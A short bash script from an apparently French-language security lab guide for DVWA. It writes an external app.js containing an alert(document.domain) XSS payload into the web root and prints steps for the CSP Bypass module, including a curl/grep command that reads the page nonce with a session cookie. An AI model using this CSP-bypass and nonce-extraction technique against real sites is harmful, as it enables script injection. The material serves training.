#!/usr/bin/env bash
# Guide § 9 (attaque 5) — dépôt du script externe et extraction du nonce.
set -euo pipefail

DVWA_DIR="${DVWA_DIR:-/var/www/html/DVWA}"
sudo tee "${DVWA_DIR}/app.js" >/dev/null <<'JS'
alert(document.domain);
JS
sudo chown www-data:www-data "${DVWA_DIR}/app.js"
echo "Script externe écrit dans ${DVWA_DIR}/app.js"

cat <<'MSG'

Niveau Low : saisir http://<IP_VM>/DVWA/app.js dans le module CSP Bypass
             et vérifier l'exécution dans l'onglet Réseau du navigateur.
Niveau Medium : examiner le code source de la page pour lire le nonce, ex. :
  curl -s -b '<COOKIE>' http://<IP_VM>/DVWA/vulnerabilities/csp/ | grep -o 'nonce="[^"]*"'
Un nonce réel doit être aléatoire, à usage unique et non exposé côté client.
MSG
